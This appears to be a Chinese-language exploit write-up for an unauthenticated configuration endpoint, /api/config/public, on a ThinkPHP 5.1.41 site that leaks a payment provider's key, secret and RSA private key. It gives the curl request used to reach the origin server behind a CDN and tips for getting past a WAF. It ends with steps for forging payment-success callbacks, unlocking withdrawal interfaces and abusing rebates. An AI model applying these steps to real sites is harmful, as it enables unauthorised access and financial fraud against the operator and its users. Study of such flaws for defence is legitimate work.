# ThinkPHP 5.1.41 `/api/config/public` 未授权配置泄露

## 影响面
- 组件：自研 SPA 站点后端，ThinkPHP 5.1.41，`{code,msg,data}` 统一响应
- 入口：`GET /api/config/public`（免鉴权白名单路由）
- 泄露：第三方支付 dogpay 的 key / secret / **RSA 私钥**、提现回调地址、邀请/提现/VIP 参数
- 判级：high（直接构成资金面伪造回调/签名输入）

## 前置条件
1. 站点为前端 SPA + `/api` 后端分离；`/api/config/public` 未加认证中间件。
2. 能访问到 API 域。前端资源域与 API 域可能不同，API 基址藏在入口 JS 里：
   `grep -oE 'https?://[^"'"'"' ]+/api' assets/index-*.js`
3. API 域默认走 CDN/代理时，需取源站 IP 并 `--resolve` 钉住，否则可能命中错误 vhost
   （该应用所在 IP 的默认 vhost 未必就是它）。
4. Host 头必须是该应用绑定的域名之一（本例 api 子域与其主域同体），否则返回别的站点。

## 请求与回显（凭据已脱敏）
```
GET /api/config/public HTTP/1.1
Host: <api-host>
```
```
curl -sk --noproxy '*' --resolve <api-host>:443:<origin-ip> https://<api-host>/api/config/public
```
```http
HTTP/1.1 200 OK
Content-Length: 8718
{"code":200,"msg":"success","data":{
  "dogpay_key":"<REDACTED>",
  "dogpay_secret":"<REDACTED>",
  "dogpay_private_key":"-----BEGIN RSA PRIVATE KEY-----\n<REDACTED>\n-----END RSA PRIVATE KEY-----",
  "dogpay_withdraw_callback_url":"https://<internal-host>/...",
  ...提现/邀请/VIP 参数...
}}
```

## 阴性对照（必做）
```
GET /api/user/info  →  200 {"code":401,"msg":"请先登录"}
```
说明：站点整体鉴权是生效的，泄露来自 `config/public` 被列入白名单，而不是全站开放。
同 Host 换主域（`www.<main-domain>`）返回同一份响应体，可确认是同一应用的多域名绑定。

## 判据
- HTTP 200
- `code=200` 且 `data` 非空
- 出现 `dogpay_key` / `dogpay_secret` / `dogpay_private_key`（含 `BEGIN RSA PRIVATE KEY`）/ `dogpay_withdraw_callback_url`
- 体量与字段数要重读并 diff：此类配置接口会随业务上线新增字段（新增支付通道/新参数），
  历史上多次出现"第一次看只有 3 个字段、隔天变成十几个字段"的情况。

## 失败常见原因
1. **Host 不对** → 默认 vhost 返回其他站点、404 或证书不匹配。用目标真实域名，不要用 IP 直连。
2. **走代理命中 CDN** → 必须 `--noproxy '*'` + `--resolve <host>:443:<origin-ip>`；
   否则拿到的可能是 CDN 边缘节点上的缓存/拦截页。
3. **API 域判断错** → 前端域 ≠ API 域，先从前端 JS 里抽基址，不要凭空猜 `api.<frontend-domain>`。
4. **WAF 拦截** → 403/412/JS 挑战；换 Host 变体或降低频率后再试。
5. **版本/部署差异** → 该路由是开发者手写的公开配置接口，非框架默认路由；
   其他 ThinkPHP 5.1 站点不一定存在，需按第 3 步的路径字典枚举。
6. 路由大小写/前缀敏感：本例 `/api/config/public` 精确匹配，`s=api/config/public` 之类的
   框架参数化写法也会 200，但只是路由定义命中，不代表任意路径可达。

## 后续利用方向（拿到配置之后）
- `dogpay_key` + `dogpay_secret`：按 dogpay 回调规范复算签名，尝试伪造支付成功回调入账；
  先用 1 元小额/不存在的订单号做无副作用验证。
- `dogpay_private_key`：用于请求体签名或字段解密，可还原前端加密参数、打通下单/提现接口。
- `dogpay_withdraw_callback_url`：暴露内部结算域名，可作为内网/同团伙资产继续侦察的入口。
- 配置中常同时含管理员侧阈值参数，可用于优惠/邀请返利的业务逻辑滥用（需单独验证）。
